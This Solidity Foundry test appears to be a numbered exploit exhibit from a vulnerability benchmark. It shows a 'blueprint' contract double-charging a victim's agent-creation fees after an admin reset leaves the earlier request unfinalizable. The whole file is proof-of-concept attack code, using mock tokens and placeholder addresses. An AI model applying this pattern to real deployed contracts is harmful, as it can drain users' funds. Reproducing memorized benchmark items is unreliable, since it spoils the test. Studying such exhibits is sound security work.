// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_205_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        _setupPayment();

        address victim = address(0xB0B);
        address attacker = address(0xA77);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("project");
        string memory prop = "proposal";
        uint256 balBefore = mockToken.balanceOf(victim);

        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithToken(pid, prop, address(0), "url1", address(mockToken));

        vm.prank(victim);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid, prop, address(0), "url2", address(mockToken)
            )
        );
        require(ok, "second create failed");

        blueprint.resetAgentCreationStatus(victim, 0);

        address worker = address(0x1234);
        vm.prank(worker);
        (bool okSubmit, ) = address(blueprint).call(
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req1)
        );
        assertFalse(okSubmit, "old request still finalizable");

        assertEq(balBefore - mockToken.balanceOf(victim), 200e18, "fees not double charged");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }
}
